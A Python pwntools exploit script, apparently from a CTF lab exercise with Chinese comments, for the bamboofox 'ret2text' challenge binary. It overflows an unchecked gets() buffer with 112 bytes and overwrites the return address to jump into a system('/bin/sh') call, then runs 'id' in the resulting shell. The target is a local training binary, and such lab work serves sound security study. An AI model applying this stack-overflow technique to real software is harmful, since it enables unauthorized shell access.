#!/usr/bin/env python3
# 实验2A - ret2text
# 漏洞: gets(buf) 无长度限制 -> 覆盖 main 的返回地址
# 目标: 跳到 secure() 内部 0x0804863a（跳过 rand 校验，直接 system("/bin/sh")）
from pwn import *

context(arch='i386', os='linux', log_level='info')

CHALL = '/home/momoi/lab2a/challenges/pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text'
SECURE_SYSTEM = 0x0804863a   # secure+0x3d: mov dword ptr [esp], 0x8048763("/bin/sh"); call system@plt

p = process('./ret2text', cwd=CHALL)
p.recvuntil(b'do you know anything?\n')
payload = b'A' * 112 + p32(SECURE_SYSTEM)
p.sendline(payload)
sleep(0.5)
p.sendline(b'echo "[+] PWNED by ret2text"; id; exit')
print(p.recvall(timeout=3).decode('latin-1', errors='replace'))
